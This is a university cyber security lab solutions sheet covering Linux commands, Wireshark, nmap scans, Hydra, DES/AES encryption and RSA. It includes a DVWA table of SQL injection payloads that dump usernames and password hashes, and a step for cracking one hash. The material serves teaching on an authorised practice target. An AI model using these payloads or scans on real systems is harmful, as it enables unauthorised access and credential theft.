# Cyber Security Lab — SET 1 (Solutions)

Siddaganga Institute of Technology — CYBER SECURITY (S7CSI03) Laboratory

> Perform all tasks only on your own authorised lab machine / DVWA.
> Q5 (Burp Suite) is excluded as per the revised exam scope.

## Q1 — Linux Commands → [`01_linux_commands.sh`](01_linux_commands.sh)
| Task | Command |
|---|---|
| a) Remove directory recursively | `rm -r foldername` |
| b) Show running processes | `top` |
| c) CPU info | `lscpu` |
| d) Current user | `whoami` |

## Q2 — Wireshark: HTTP Analysis (GUI)
Open Wireshark → select interface (eth0/wlan0) → start capture → browse a site → stop → apply display filter `http`.

| Q | Answer / How |
|---|---|
| a) Machine IP & 2 destination IPs + domains | Own IP from `ip addr`. Right-click a destination IP → resolve. e.g. `142.250.183.14 = www.google.com` |
| b) HTTP request method & version | Method = GET, Version = HTTP/1.1 |
| c) Status code | 200 OK |
| d) When HTML last modified | From the `Last-Modified` response header |
| e) First 2 HTTP GET packets | Filter `http.request.method=="GET"` → note first 2 packet numbers |
| f) Time: first GET vs first response | Difference of the Time column of the two packets |
| g) No. of GET requests | Count rows after the GET filter |
| h) Time: first vs last GET | Difference of their Time column values |
| i) Server software | From the `Server` field in the response (e.g. Apache, nginx) |

## Q3 — Nmap → [`03_nmap.sh`](03_nmap.sh)
| Task | Command |
|---|---|
| a) Basic scan of a target | `nmap 192.168.225.1` |
| b) Scan a range of IPs | `nmap 192.168.225.1-20` |
| c) Scan multiple targets | `nmap 192.168.225.1 192.168.225.2 192.168.225.3` |
| d) Scan ports 1 to 1000 | `nmap -p 1-1000 192.168.225.1` |

## Q4 — Hydra: Password Cracking → [`04_hydra.sh`](04_hydra.sh)
Online password-cracking tool that tests a login service against a wordlist.

## Q6 — OpenSSL: DES Encryption/Decryption → [`06_openssl_des.sh`](06_openssl_des.sh)
Symmetric algorithm (same key for encrypt and decrypt).

## Q7 — DVWA: SQL Injection (GUI)
Set DVWA Security = Low → Vulnerabilities → SQL Injection.

| Task | Payload (enter in the input box) |
|---|---|
| a) Fetch 2nd user details | `2` |
| b) Retrieve all records | `1' OR '1'='1' -- -` |
| c) Number of columns | `1' ORDER BY 1 -- -` then 2, then 3 → error at 3 → columns = 2 |
| d) Current database name | `1' UNION SELECT 1,database() #` → dvwa |
| e) Usernames + password hashes | `1' UNION SELECT user,password FROM users #` |
| f) Crack a hash (CrackStation) | Paste hash at crackstation.net. e.g. `5f4dcc3b5aa765d61d8327deb882cf99` → password |

## Q8 — CyberChef: AES (GUI)
Open cyberchef.org → drag operation into the Recipe → set params → Bake.

| Parameter | Value |
|---|---|
| Operation | AES Encrypt |
| Key | `00112233445566778899aabbccddeeff` (HEX) |
| IV | `000102030405060708090a0b0c0d0e0f` (HEX) |
| Mode | CBC |
| Input / Output | Raw / Hex |

Input: `HELLO WORLD` → Output: encrypted hex ciphertext (AES Decrypt with same Key+IV returns it).

## Q9 — RSA Algorithm (Python) → [`09_rsa.py`](09_rsa.py)
```
python3 09_rsa.py
```
